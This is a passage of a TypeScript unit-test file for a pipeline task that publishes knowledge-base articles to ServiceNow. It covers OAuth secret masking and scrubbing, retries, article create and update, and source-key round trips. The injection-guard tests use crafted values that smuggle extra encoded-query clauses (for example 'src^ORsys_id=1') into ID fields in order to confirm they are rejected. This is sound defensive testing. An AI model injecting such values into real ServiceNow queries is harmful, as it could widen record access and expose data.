/**
 * Tests/L0.ts
 * Unit tests for the PublishKbArticle task modules.
 * HTTP calls are mocked with nock; tasks.setSecret is spy-patched.
 */
import { describe, it, before, after, afterEach } from 'mocha';
import assert = require('assert');
import nock = require('nock');
import tasks = require('azure-pipelines-task-lib/task');
import * as ttm from 'azure-pipelines-task-lib/mock-test';

import * as fs from 'fs';
import * as net from 'net';
import * as os from 'os';
import * as nodePath from 'path';
import * as auth from '../src/auth';
import * as htmlValidate from '../src/html-validate';
import { cssHasDangerousConstruct } from '../src/uri-scheme-guard';
import * as client from '../src/servicenow-client';
import { formatDryRunReport, DryRunPlan } from '../src/dry-run';
import { extractLocalImageRefs, rewriteImageSrcs } from '../src/image-rewrite';
import { processArticleImages, syncImageAttachment, contentTypeFor, isRefusedImageType, fileSha256, listArticleAttachments, uploadAttachment, deleteAttachment, MAX_ATTACHMENT_BYTES } from '../src/attachments';
import * as manifest from '../src/manifest';
import { snRequest, withRetry } from '../src/servicenow-http';
import { migrationNotice, MIGRATION_URL } from '../src/deprecation-notice';
import { fakeKbInstance, FakeKbInstance } from './fake-kb-instance';
// Direct unit tests for the shared retry.ts module (retryAsync + parseRetryAfterMs).
import './RetryL0';
// Direct unit tests for the shared html-sanitizer.ts allowlist policy and
// sanitizeHtmlForPublish's full-document <body> extraction/splice (#820/#835).
import './AllowlistSanitizerL0';
import './CssTokenizerL0';
import './NestingDepthL0';
// This task's behavioural rows of the cross-task output-boundary class table
// (the structural half lives in TerraformTaskV5/Tests/OutputBoundaryClassL0.ts).
import './OutputBoundaryClassL0';
// Prototype-pollution-safe lookup class test (issues #884/#897).
import './PrototypeSafeLookupClassL0';
// End-to-end coverage for index.ts's SIGTERM/SIGINT/uncaughtException/
// unhandledRejection registration (#1113).
import './SignalHandlerL0';

const INSTANCE = 'testinstance';
const BASE_URL = `https://${INSTANCE}.service-now.com`;
const HEADERS = {
    Authorization: 'Bearer test-token',
    'Content-Type': 'application/json',
    Accept: 'application/json',
};

// ---------------------------------------------------------------------------
// migrationNotice (deprecation-notice.ts)
// ---------------------------------------------------------------------------

describe('migrationNotice', () => {
    const notice = migrationNotice('PublishKbArticle', 'PipelinePublishKbArticle');

    it('names this task and its replacement', () => {
        assert.ok(notice.includes('PublishKbArticle'));
        assert.ok(notice.includes('PipelinePublishKbArticle'));
    });

    it('points at the documented migration URL', () => {
        assert.ok(notice.includes(MIGRATION_URL));
    });

    it('stays on one line so the ##vso logissue command is not split', () => {
        assert.ok(!/[\r\n]/.test(notice));
    });

    it('says the current build is unaffected, since the warning must not read as a failure', () => {
        assert.ok(/unaffected/i.test(notice));
    });
});

// ---------------------------------------------------------------------------
// Spy helpers for tasks.setSecret / tasks.warning
// ---------------------------------------------------------------------------
const capturedSecrets: string[] = [];
const capturedWarnings: string[] = [];
let origSetSecret: typeof tasks.setSecret;
let origWarning: typeof tasks.warning;

before(() => {
    origSetSecret = tasks.setSecret;
    // Monkey-patch on the shared CommonJS module object — works because both
    // this file and auth.ts import the same cached module instance.
    (tasks as Record<string, unknown>)['setSecret'] = (val: string) => {
        capturedSecrets.push(val);
    };
    origWarning = tasks.warning;
    (tasks as Record<string, unknown>)['warning'] = (message: string) => {
        capturedWarnings.push(message);
    };
    // Prevent nock from allowing unmocked requests to escape to the network.
    nock.disableNetConnect();
});

after(() => {
    tasks.setSecret = origSetSecret;
    (tasks as Record<string, unknown>)['warning'] = origWarning;
    nock.enableNetConnect();
});

afterEach(() => {
    capturedSecrets.length = 0;
    capturedWarnings.length = 0;
    nock.cleanAll();
});

// ===========================================================================
// servicenow-client — sysparm_query injection guard (assertQueryValueSafe)
// ===========================================================================
describe('servicenow-client sysparm_query injection guard', () => {
    const GUARD_MSG = /must not contain '\^' or newline|InvalidQueryValue/;

    it('findOrCreateCategory rejects a kbId containing ^ (encoded-query control char)', async () => {
        await assert.rejects(() => client.findOrCreateCategory(INSTANCE, HEADERS, 'kb^label=evil', 'cat'), GUARD_MSG);
    });

    it('findOrCreateCategory rejects a categoryName containing a newline', async () => {
        await assert.rejects(() => client.findOrCreateCategory(INSTANCE, HEADERS, 'kb1', 'cat\nname'), GUARD_MSG);
    });

    it('findOrCreateCategory rejects a parentCategoryId containing ^', async () => {
        await assert.rejects(() => client.findOrCreateCategory(INSTANCE, HEADERS, 'kb1', 'cat', 'p^q'), GUARD_MSG);
    });

    it('findArticleBySourceKey rejects a sourceKey containing ^ (markdown front-matter injection)', async () => {
        await assert.rejects(() => client.findArticleBySourceKey(INSTANCE, HEADERS, 'src^ORsys_id=1'), GUARD_MSG);
    });

    it('findArticleBySourceKey rejects a sourceKey containing a newline', async () => {
        await assert.rejects(() => client.findArticleBySourceKey(INSTANCE, HEADERS, 'src\nkey'), GUARD_MSG);
    });

    it('findArticleBySourceKey rejects a kbId containing ^', async () => {
        await assert.rejects(() => client.findArticleBySourceKey(INSTANCE, HEADERS, 'cleankey', 'kb^1'), GUARD_MSG);
    });

    it('listArticleAttachments rejects an articleId containing ^ (encoded-query control char)', async () => {
        await assert.rejects(() => listArticleAttachments(INSTANCE, HEADERS, 'id^ORtable_sys_id=1'), GUARD_MSG);
    });

    it('listArticleAttachments rejects an articleId containing a newline', async () => {
        await assert.rejects(() => listArticleAttachments(INSTANCE, HEADERS, 'id\nvalue'), GUARD_MSG);
    });

    it('allows clean values through the guard (mocked HTTP returns no match)', async () => {
        // Twice: the key is looked up in Meta and in meta_description.
        nock(BASE_URL).get('/api/now/table/kb_knowledge').query(true).times(2).reply(200, { result: [] });
        const res = await client.findArticleBySourceKey(INSTANCE, HEADERS, 'clean-source-key');
        assert.strictEqual(res, null);
    });
});

// ===========================================================================
// auth — getOAuthToken
// ===========================================================================
describe('auth.getOAuthToken', () => {
    it('POSTs to oauth_token.do and returns access_token', async () => {
        nock(BASE_URL)
            .post('/oauth_token.do')
            .reply(200, { access_token: 'tok_abc123' });

        const token = await auth.getOAuthToken(INSTANCE, 'clientId', 'clientSecret');
        assert.strictEqual(token, 'tok_abc123');
    });

    it('calls tasks.setSecret on the returned token', async () => {
        nock(BASE_URL)
            .post('/oauth_token.do')
            .reply(200, { access_token: 'secret_token' });

        await auth.getOAuthToken(INSTANCE, 'cid', 'csec');
        assert.ok(
            capturedSecrets.includes('secret_token'),
            'tasks.setSecret should be called with the access token',
        );
    });

    it('calls tasks.setSecret on the clientSecret input itself, not just the returned token', async () => {
        nock(BASE_URL)
            .post('/oauth_token.do')
            .reply(200, { access_token: 'irrelevant_token' });

        await auth.getOAuthToken(INSTANCE, 'cid', 'super-secret-client-value');
        assert.ok(
            capturedSecrets.includes('super-secret-client-value'),
            'tasks.setSecret should be called with the clientSecret input, so it is masked even if it leaks ' +
            'before the token exchange completes (e.g. in a request-body log or an unhandled error)',
        );
    });

    it('retries a transient 5xx on the token endpoint then succeeds (#562)', async () => {
        nock(BASE_URL)
            .post('/oauth_token.do')
            .reply(503, { error: 'busy' })
            .post('/oauth_token.do')
            .reply(200, { access_token: 'tok_after_retry' });

        const token = await auth.getOAuthToken(INSTANCE, 'cid', 'csec');
        assert.strictEqual(token, 'tok_after_retry');
    });

    it('throws on HTTP error', async () => {
        nock(BASE_URL)
            .post('/oauth_token.do')
            .reply(401, { error: 'invalid_client' });

        await assert.rejects(
            () => auth.getOAuthToken(INSTANCE, 'bad', 'creds'),
            /Error obtaining OAuth token|OAuthTokenError/,
        );
    });

    it('scrubs a reflected client secret (raw and URL-encoded) from the error message (#647)', async () => {
        const secret = 'reflected-client-secret-value+/=';
        nock(BASE_URL)
            .post('/oauth_token.do')
            .reply(400, {
                error: 'invalid_request',
                error_description:
                    `parameter client_secret=${secret} rejected; ` +
                    `also seen encoded as ${encodeURIComponent(secret)}`,
            });

        await assert.rejects(
            () => auth.getOAuthToken(INSTANCE, 'cid', secret),
            (err: Error) => {
                assert.ok(!err.message.includes(secret), 'raw client secret must not reach the failure message');
                assert.ok(
                    !err.message.includes(encodeURIComponent(secret)),
                    'URL-encoded client secret must not reach the failure message',
                );
                assert.ok(err.message.includes('***'), 'scrub marker should replace the secret');
                return true;
            },
        );
    });

    it('scrubs the form-urlencoded WIRE form of a secret with divergent encodings (#647)', async () => {
        // A secret containing space, quote, and tilde makes all four
        // serializations differ: raw, URLSearchParams wire form (space -> '+'),
        // encodeURIComponent (space -> '%20'), and JSON-escaped ("\""). The
        // wire form is what a reflecting server most plausibly echoes — the
        // original fix scrubbed only encodeURIComponent and would leak it.
        const secret = 'my secret "pass" ~end';
        const wireForm = new URLSearchParams({ s: secret }).toString().slice(2);
        assert.notStrictEqual(wireForm, encodeURIComponent(secret), 'test premise: encodings must diverge');
        // Reflect the wire form verbatim AND the raw secret inside a JSON body —
        // the JSON serializer turns the raw quote into \" in the raw response
        // bytes, exercising the JSON-escaped scrub variant too.
        nock(BASE_URL)
            .post('/oauth_token.do')
            .reply(400, {
                error: 'invalid_request',
                error_description: `bad client_secret=${wireForm} raw=${secret}`,
            });

        await assert.rejects(
            () => auth.getOAuthToken(INSTANCE, 'cid', secret),
            (err: Error) => {
                assert.ok(!err.message.includes(wireForm), `wire-encoded secret must be scrubbed (got: ${err.message})`);
                assert.ok(!err.message.includes('my+secret'), 'no wire-form fragment may survive');
                assert.ok(!err.message.includes('my secret'), 'no raw fragment may survive');
                return true;
            },
        );
    });

    it('scrubs a secret that would straddle the 500-char truncation boundary (#647)', async () => {
        // Scrubbing runs BEFORE truncation in servicenow-http, so a secret
        // positioned across the boundary can never survive as a partial prefix.
        const secret = 'straddle-secret-ABCDEFGHIJKLMNOP';
        const body = 'x'.repeat(490) + secret + 'trailing';
        nock(BASE_URL)
            .post('/oauth_token.do')
            .reply(400, body);

        await assert.rejects(
            () => auth.getOAuthToken(INSTANCE, 'cid', secret),
            (err: Error) => {
                // Truncation-only (the pre-fix behavior) would leave exactly
                // the first 10 secret chars ('straddle-s') before the cut.
                assert.ok(
                    !err.message.includes('straddle-s'),
                    'no prefix of the secret may survive truncation',
                );
                return true;
            },
        );
    });
});

// ===========================================================================
// auth — basicAuthHeader
// ===========================================================================
describe('auth.basicAuthHeader', () => {
    it('returns correct base64 Basic header', () => {
        const header = auth.basicAuthHeader('alice', 'p@ss');
        const expected = `Basic ${Buffer.from('alice:p@ss').toString('base64')}`;
        assert.strictEqual(header, expected);
    });

    it('calls tasks.setSecret on the password', () => {
        auth.basicAuthHeader('bob', 'mypassword');
        assert.ok(
            capturedSecrets.includes('mypassword'),
            'tasks.setSecret should be called with the password',
        );
    });

    it('also calls tasks.setSecret on the base64-encoded credentials, not just the raw password', () => {
        const header = auth.basicAuthHeader('carol', 'anotherpassword');
        const encoded = Buffer.from('carol:anotherpassword').toString('base64');
        assert.ok(
            capturedSecrets.includes(encoded),
            'tasks.setSecret should also be called with the base64-encoded credentials, since ADO log ' +
            'masking matches literal registered strings and the encoded header value is a different ' +
            'string than the raw password',
        );
        assert.strictEqual(header, `Basic ${encoded}`);
    });
});

// ===========================================================================
// servicenow-http — withRetry
// ===========================================================================
describe('servicenow-http.withRetry', () => {
    it('retries a bounded number of times on a 5xx then succeeds', async () => {
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge')
            .reply(503, { error: 'busy' })
            .post('/api/now/table/kb_knowledge')
            .reply(201, { result: { sys_id: 'retried_id', number: 'KB0099', workflow_state: 'draft' } });

        const logs: string[] = [];
        const resp = await withRetry(
            () => snRequest('POST', `${BASE_URL}/api/now/table/kb_knowledge`, { headers: HEADERS, body: {} }),
            { retries: 2, baseDelayMs: 1, log: (m) => logs.push(m) },
        );
        assert.strictEqual((resp.data.result as { sys_id: string }).sys_id, 'retried_id');
        assert.strictEqual(logs.length, 1, 'should log exactly one retry attempt');
    });

    it('does not retry a 4xx -- fails on the first attempt', async () => {
        let calls = 0;
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge')
            .reply(() => {
                calls++;
                return [400, { error: 'bad request' }];
            });

        const logs: string[] = [];
        await assert.rejects(
            withRetry(
                () => snRequest('POST', `${BASE_URL}/api/now/table/kb_knowledge`, { headers: HEADERS, body: {} }),
                { retries: 2, baseDelayMs: 1, log: (m) => logs.push(m) },
            ),
            /failed with status 400/,
        );
        assert.strictEqual(calls, 1, 'a 4xx must not be retried');
        assert.strictEqual(logs.length, 0);
    });

    it('retries on a pure transport failure (no response received)', async () => {
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge')
            .replyWithError('socket hang up')
            .post('/api/now/table/kb_knowledge')
            .reply(201, { result: { sys_id: 'ok_after_transport_retry', number: 'KB0100', workflow_state: 'draft' } });

        const logs: string[] = [];
        const resp = await withRetry(
            () => snRequest('POST', `${BASE_URL}/api/now/table/kb_knowledge`, { headers: HEADERS, body: {} }),
            { retries: 2, baseDelayMs: 1, log: (m) => logs.push(m) },
        );
        assert.strictEqual((resp.data.result as { sys_id: string }).sys_id, 'ok_after_transport_retry');
        assert.strictEqual(logs.length, 1);
    });

    it('retries a 429 Too Many Requests then succeeds (#584)', async () => {
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge')
            .reply(429, { error: 'rate limited' })
            .post('/api/now/table/kb_knowledge')
            .reply(201, { result: { sys_id: 'ok_after_429', number: 'KB0101', workflow_state: 'draft' } });

        const logs: string[] = [];
        const resp = await withRetry(
            () => snRequest('POST', `${BASE_URL}/api/now/table/kb_knowledge`, { headers: HEADERS, body: {} }),
            { retries: 2, baseDelayMs: 1, log: (m) => logs.push(m) },
        );
        assert.strictEqual((resp.data.result as { sys_id: string }).sys_id, 'ok_after_429');
        assert.strictEqual(logs.length, 1, 'a 429 should trigger exactly one retry here');
    });

    it('honors a 429 Retry-After header instead of the exponential backoff (#584)', async () => {
        // Retry-After: 0 (retry immediately) is honored, so the retry sleep is ~0ms
        // rather than the 5000ms baseDelayMs backoff. A generous upper bound proves
        // the header was honored without a brittle exact-timing assertion (and a
        // regression that ignored it would blow the 5s wait, not silently pass).
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge')
            .reply(429, { error: 'rate limited' }, { 'Retry-After': '0' })
            .post('/api/now/table/kb_knowledge')
            .reply(201, { result: { sys_id: 'ok_after_retry_after', number: 'KB0102', workflow_state: 'draft' } });

        const start = Date.now();
        const resp = await withRetry(
            () => snRequest('POST', `${BASE_URL}/api/now/table/kb_knowledge`, { headers: HEADERS, body: {} }),
            { retries: 2, baseDelayMs: 5000 },
        );
        const elapsed = Date.now() - start;
        assert.strictEqual((resp.data.result as { sys_id: string }).sys_id, 'ok_after_retry_after');
        assert.ok(elapsed < 1000, `expected the honored 0s Retry-After, not the 5s backoff; elapsed ${elapsed}ms`);
    });
});

// ===========================================================================
// servicenow-client — createKnowledgeArticle (create-new path)
// ===========================================================================
describe('client.createKnowledgeArticle', () => {
    it('POSTs to kb_knowledge and returns the new article', async () => {
        const articlePayload = {
            sys_id: 'new_sys_id',
            number: 'KB0001',
            short_description: 'Test Article',
            workflow_state: 'draft',
        };
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge')
            .reply(201, { result: articlePayload });

        const article = await client.createKnowledgeArticle(
            INSTANCE, HEADERS, 'kb123', 'Test Article', '<p>Content</p>', 'author1',
        );
        assert.strictEqual(article.sys_id, 'new_sys_id');
        assert.strictEqual(article.number, 'KB0001');
    });

    it('includes wiki-source sentinel in Meta and meta_description when sourceKey is given', async () => {
        let capturedBody: Record<string, unknown> = {};
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge', (body: Record<string, unknown>) => {
                capturedBody = body;
                return true;
            })
            .reply(201, { result: { sys_id: 's1', number: 'KB0002', workflow_state: 'draft', meta: 'wiki-source: my-source-key' } });

        await client.createKnowledgeArticle(
            INSTANCE, HEADERS, 'kb123', 'Title', '<p>HTML</p>', 'author',
            undefined, undefined, 'draft', 'my-source-key',
        );
        // Meta is where the key is relied on; meta_description is still written
        // for whatever reads only that (see SOURCE_KEY_FIELDS).
        assert.strictEqual(capturedBody['meta'], 'wiki-source: my-source-key');
        assert.strictEqual(
            capturedBody['meta_description'],
            'wiki-source: my-source-key',
        );
    });

    it('writes neither field when no sourceKey is given', async () => {
        let capturedBody: Record<string, unknown> = {};
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge', (body: Record<string, unknown>) => {
                capturedBody = body;
                return true;
            })
            .reply(201, { result: { sys_id: 's1', number: 'KB0002', workflow_state: 'draft' } });

        await client.createKnowledgeArticle(INSTANCE, HEADERS, 'kb123', 'Title', '<p>HTML</p>', 'author');
        assert.ok(!('meta' in capturedBody) && !('meta_description' in capturedBody), JSON.stringify(capturedBody));
        assert.deepStrictEqual(capturedWarnings, [], 'an article published without a key has no key to lose');
    });

    it('maps workflowState=publish to workflow_state=published', async () => {
        let capturedBody: Record<string, unknown> = {};
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge', (body: Record<string, unknown>) => {
                capturedBody = body;
                return true;
            })
            .reply(201, { result: { sys_id: 's2', number: 'KB0003', workflow_state: 'published' } });

        await client.createKnowledgeArticle(
            INSTANCE, HEADERS, 'kb123', 'Title', '<p>HTML</p>', 'author',
            undefined, undefined, 'publish',
        );
        assert.strictEqual(capturedBody['workflow_state'], 'published');
    });

    it('#372/#29: throws a clear error instead of a generic TypeError when a 2xx response is not a JSON article object', async () => {
        // Mirrors servicenow-http.ts's documented fallback: a non-JSON 2xx body
        // (e.g. a corporate proxy/WAF returning an HTML page) parses to `data = {}`,
        // so `result` is undefined -- this must be a clear ArticleNotObject error,
        // not an unguarded `undefined.sys_id` crash further up the call chain.
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge')
            .reply(200, '<html>Not the ServiceNow API you expected</html>');

        await assert.rejects(
            () => client.createKnowledgeArticle(INSTANCE, HEADERS, 'kb123', 'Title', '<p>HTML</p>', 'author'),
            /no article object in "result"|ArticleNotObject/,
        );
    });
});

// ===========================================================================
// servicenow-client — updateKnowledgeArticle (update path)
// ===========================================================================
// ===========================================================================
// servicenow-client — getArticle / articleId path encoding (#449)
// ===========================================================================
describe('client.getArticle', () => {
    it('#449: encodeURIComponent-encodes an articleId containing a path-manipulation character', async () => {
        // Without encoding, an articleId of 'a/b' would splice an extra path
        // segment into the REST URL. nock matches the literal outgoing path, so
        // this only passes if the client sends the percent-encoded segment.
        const article = { sys_id: 'a/b', number: 'KB0099', short_description: 'T', workflow_state: 'draft' };
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge/a%2Fb')
            .reply(200, { result: article });

        const found = await client.getArticle(INSTANCE, HEADERS, 'a/b');
        assert.strictEqual(found.sys_id, 'a/b');
    });

    it('#372/#29: throws a clear error instead of a generic TypeError when a 2xx response is not a JSON article object', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge/art_missing')
            .reply(200, '<html>Not the ServiceNow API you expected</html>');

        await assert.rejects(
            () => client.getArticle(INSTANCE, HEADERS, 'art_missing'),
            /no article object in "result"|ArticleNotObject/,
        );
    });

    it('#506: retries a transient 503 on the read-only GET, then succeeds', async () => {
        const article = { sys_id: 'art_retry', number: 'KB0098', short_description: 'T', workflow_state: 'draft' };
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge/art_retry')
            .reply(503, { error: 'busy' })
            .get('/api/now/table/kb_knowledge/art_retry')
            .reply(200, { result: article });

        const found = await client.getArticle(INSTANCE, HEADERS, 'art_retry');
        assert.strictEqual(found.sys_id, 'art_retry');
    });
});

describe('client.updateKnowledgeArticle', () => {
    it('GETs existing article then PATCHes with updated fields', async () => {
        const existingArticle = {
            sys_id: 'art_001',
            number: 'KB0010',
            short_description: 'Old Title',
            workflow_state: 'draft',
            kb_knowledge_base: 'kb123',
        };
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge/art_001')
            .reply(200, { result: existingArticle });

        let patchedBody: Record<string, unknown> = {};
        nock(BASE_URL)
            .patch('/api/now/table/kb_knowledge/art_001', (body: Record<string, unknown>) => {
                patchedBody = body;
                return true;
            })
            .reply(200, { result: { ...existingArticle, short_description: 'New Title' } });

        const updated = await client.updateKnowledgeArticle(
            INSTANCE, HEADERS, 'art_001', 'New Title',
        );
        assert.strictEqual(updated.short_description, 'New Title');
        assert.strictEqual(patchedBody['short_description'], 'New Title');
    });

    it('extracts kb_id from reference-field object when kb_knowledge_base is a dict', async () => {
        const existingArticle = {
            sys_id: 'art_002',
            number: 'KB0011',
            short_description: 'Title',
            workflow_state: 'draft',
            // Reference field returned as object with value/link
            kb_knowledge_base: { value: 'kb_ref_id', link: 'https://...' },
        };
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge/art_002')
            .reply(200, { result: existingArticle });

        nock(BASE_URL)
            .patch('/api/now/table/kb_knowledge/art_002')
            .reply(200, { result: { ...existingArticle, short_description: 'Updated' } });

        const updated = await client.updateKnowledgeArticle(
            INSTANCE, HEADERS, 'art_002', 'Updated',
        );
        assert.strictEqual(updated.short_description, 'Updated');
    });

    it('stamps wiki-source sentinel when missing', async () => {
        const existingArticle = {
            sys_id: 'art_003',
            number: 'KB0012',
            short_description: 'Title',
            workflow_state: 'draft',
            kb_knowledge_base: 'kb123',
            meta_description: '',
        };
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge/art_003')
            .reply(200, { result: existingArticle });

        let patchedBody: Record<string, unknown> = {};
        nock(BASE_URL)
            .patch('/api/now/table/kb_knowledge/art_003', (body: Record<string, unknown>) => {
                patchedBody = body;
                return true;
            })
            .reply(200, { result: { ...existingArticle, meta_description: 'wiki-source: key1' } });

        await client.updateKnowledgeArticle(
            INSTANCE, HEADERS, 'art_003', 'Title', undefined, undefined,
            undefined, undefined, undefined, 'key1',
        );
        assert.strictEqual(patchedBody['meta_description'], 'wiki-source: key1');
    });

    it('#372/#29: throws a clear error instead of a generic TypeError when a 2xx PATCH response is not a JSON article object', async () => {
        const existingArticle = {
            sys_id: 'art_004',
            number: 'KB0013',
            short_description: 'Title',
            workflow_state: 'draft',
            kb_knowledge_base: 'kb123',
        };
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge/art_004')
            .reply(200, { result: existingArticle });
        nock(BASE_URL)
            .patch('/api/now/table/kb_knowledge/art_004')
            .reply(200, '<html>Not the ServiceNow API you expected</html>');

        await assert.rejects(
            () => client.updateKnowledgeArticle(INSTANCE, HEADERS, 'art_004', 'New Title'),
            /no article object in "result"|ArticleNotObject/,
        );
    });
});

// ===========================================================================
// servicenow-client — updateArticleBody
// ===========================================================================
describe('client.updateArticleBody', () => {
    it('PATCHes the text field and resolves when the 2xx response is a valid article object', async () => {
        let patchedBody: Record<string, unknown> = {};
        nock(BASE_URL)
            .patch('/api/now/table/kb_knowledge/art_010', (body: Record<string, unknown>) => {
                patchedBody = body;
                return true;
            })
            .reply(200, { result: { sys_id: 'art_010', number: 'KB0099', workflow_state: 'draft' } });

        await client.updateArticleBody(INSTANCE, HEADERS, 'art_010', '<p>New body</p>');
        assert.strictEqual(patchedBody['text'], '<p>New body</p>');
    });

    it('#372: throws a clear error instead of silently succeeding when a 2xx response is not a JSON article object', async () => {
        nock(BASE_URL)
            .patch('/api/now/table/kb_knowledge/art_011')
            .reply(200, '<html>Not the ServiceNow API you expected</html>');

        await assert.rejects(
            () => client.updateArticleBody(INSTANCE, HEADERS, 'art_011', '<p>New body</p>'),
            /no article object in "result"|ArticleNotObject/,
        );
    });
});

// ===========================================================================
// servicenow-client — findArticleBySourceKey
// ===========================================================================
//
// Canned replies, each given twice: the key is looked up in Meta and then in
// meta_description, and a row counts only when the field it was selected on
// comes back holding the key. The round-trip describe below runs the same
// lookups against rows that were actually written.
describe('client.findArticleBySourceKey', () => {
    it('returns sys_id when exactly one article matches', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge')
            .query(true) // match any query params
            .times(2)
            .reply(200, {
                result: [{
                    sys_id: 'match_id', number: 'KB0020', short_description: 'Found',
                    meta: 'wiki-source: my-key', meta_description: 'wiki-source: my-key',
                }],
            });

        const id = await client.findArticleBySourceKey(INSTANCE, HEADERS, 'my-key');
        assert.strictEqual(id, 'match_id');
    });

    it('returns null when no articles match', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge')
            .query(true)
            .times(2)
            .reply(200, { result: [] });

        const id = await client.findArticleBySourceKey(INSTANCE, HEADERS, 'missing-key');
        assert.strictEqual(id, null);
    });

    it('throws on key collision (2+ results)', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge')
            .query(true)
            .times(2)
            .reply(200, {
                result: [
                    { sys_id: 'id1', number: 'KB0021', meta: 'wiki-source: dup-key', meta_description: 'wiki-source: dup-key' },
                    { sys_id: 'id2', number: 'KB0022', meta: 'wiki-source: dup-key', meta_description: 'wiki-source: dup-key' },
                ],
            });

        await assert.rejects(
            () => client.findArticleBySourceKey(INSTANCE, HEADERS, 'dup-key'),
            /Key collision|SourceKeyCollision/,
        );
    });

    it('#372/#29 follow-up: returns null (not a TypeError) when a 2xx response is not a JSON array', async () => {
        // servicenow-http.ts defaults a non-JSON 2xx body to `data = {}` -- an
        // object, not an array. The old `(result || [])` cast kept the truthy
        // object and crashed on results[0]; Array.isArray must reject it to [].
        nock(BASE_URL)
            .get('/api/now/table/kb_knowledge')
            .query(true)
            .times(2)
            .reply(200, '<html>Not the ServiceNow API you expected</html>');

        const id = await client.findArticleBySourceKey(INSTANCE, HEADERS, 'my-key');
        assert.strictEqual(id, null);
    });
});

// ===========================================================================
// servicenow-client — the source key has to survive a round trip
//
// The describe above answers every lookup with a canned reply, so none of it
// can notice whether an article this client marked is one this client can find
// again. On an instance that rewrites meta_description from the article body it
// never could: the lookup missed on every run, and a publish with no KB*.json
// to fall back on created another article each time. These run the real
// create -> lookup -> update sequence against a stateful stand-in for the table.
// ===========================================================================
describe('servicenow-client source key round trip', () => {
    const KB = 'kb123';
    const BODY = '<h1>Module</h1><p>What the module does.</p>';
    const NOT_STORED = /SourceKeyNotStored|did not keep source key/;
    const UNCONFIRMED = /SourceKeyMatchUnconfirmed|cannot be confirmed/;

    const create = (title: string, sourceKey: string, kbId: string = KB) =>
        client.createKnowledgeArticle(INSTANCE, HEADERS, kbId, title, BODY, 'author', undefined, undefined, 'publish', sourceKey);
    const find = (sourceKey: string) => client.findArticleBySourceKey(INSTANCE, HEADERS, sourceKey, KB);
    const findInAnyKb = (sourceKey: string) => client.findArticleBySourceKey(INSTANCE, HEADERS, sourceKey);
    const republish = (articleId: string, sourceKey: string, text: string) =>
        client.updateKnowledgeArticle(INSTANCE, HEADERS, articleId, undefined, text, undefined, undefined, undefined, 'publish', sourceKey);
    // What index.ts does with a source key and nothing else to go on.
    const publish = async (title: string, sourceKey: string, text: string) => {
        const existing = await find(sourceKey);
        return existing ? republish(existing, sourceKey, text) : create(title, sourceKey);
    };
    const patchBodies = (kb: FakeKbInstance) => kb.requests.filter((r) => r.method === 'PATCH').map((r) => r.body);

    it('finds the article it created on an instance that rewrites meta_description from the body', async () => {
        const kb = fakeKbInstance(BASE_URL, { rewriteMetaDescription: true });
        const created = await create('Module A', 'module-a');

        // The instance really did discard what was written to meta_description.
        assert.strictEqual(kb.row(created.sys_id)?.['meta_description'], 'Module What the module does.');
        assert.strictEqual(await find('module-a'), created.sys_id);
    });

    it('publishes the same source key twice into one article, not two', async () => {
        const kb = fakeKbInstance(BASE_URL, { rewriteMetaDescription: true });
        const first = await publish('Module A', 'module-a', BODY);
        const second = await publish('Module A', 'module-a', '<p>The next release.</p>');

        assert.strictEqual(second.sys_id, first.sys_id, 'the second publish must update the article the first one created');
        assert.strictEqual(kb.requests.filter((r) => r.method === 'POST').length, 1, 'only the first publish may create an article');
    });

    it('marks an unmarked article once and then leaves it alone', async () => {
        const kb = fakeKbInstance(BASE_URL, { rewriteMetaDescription: true });
        const legacy = kb.seed({
            kb_knowledge_base: KB, short_description: 'Module B', text: '<p>Old</p>',
            workflow_state: 'published', meta: 'vpc, networking',
        });

        await republish(legacy.sys_id, 'module-b', '<p>New</p>');
        await republish(legacy.sys_id, 'module-b', '<p>Newer</p>');

        const [firstPatch, secondPatch] = patchBodies(kb);
        assert.strictEqual(firstPatch['meta'], 'vpc, networking\nwiki-source: module-b', 'the key is added to what Meta already held');
        assert.ok(
            !('meta' in secondPatch) && !('meta_description' in secondPatch),
            `an article that already carries the key must not be marked again: ${JSON.stringify(secondPatch)}`,
        );
        assert.strictEqual(await find('module-b'), legacy.sys_id);
    });

    it('does not match an article whose key only starts with this key', async () => {
        fakeKbInstance(BASE_URL);
        await create('Net VPC peering', 'net-vpc-peering');

        // 'wiki-source: net-vpc' is a substring of 'wiki-source: net-vpc-peering',
        // so the instance's LIKE returns that article. Taking it would publish
        // one document over another.
        assert.strictEqual(await find('net-vpc'), null);
    });

    it('picks the exact key out of several that share its prefix', async () => {
        fakeKbInstance(BASE_URL);
        await create('Net VPC peering', 'net-vpc-peering');
        const exact = await create('Net VPC', 'net-vpc');
        await create('Net VPC endpoints', 'net-vpc-endpoints');

        assert.strictEqual(await find('net-vpc'), exact.sys_id);
    });

    it('does not match an article whose key only ends with this key', async () => {
        fakeKbInstance(BASE_URL);
        await create('Net VPC', 'net-vpc');

        assert.strictEqual(await find('vpc'), null);
    });

    it('still finds the key when its line has been joined onto the search terms before it', async () => {
        const kb = fakeKbInstance(BASE_URL);
        const edited = kb.seed({ kb_knowledge_base: KB, short_description: 'Module F', meta: 'vpc, networking wiki-source: module-f' });

        assert.strictEqual(await find('module-f'), edited.sys_id);
    });

    it('does not match a key that has had text added after it on its line', async () => {
        const kb = fakeKbInstance(BASE_URL);
        kb.seed({ kb_knowledge_base: KB, short_description: 'Module G', meta: 'wiki-source: module-g, vpc' });

        // Nothing marks where a key ends except the end of its line, so this
        // reads as the key 'module-g, vpc' and not as 'module-g'. The price of
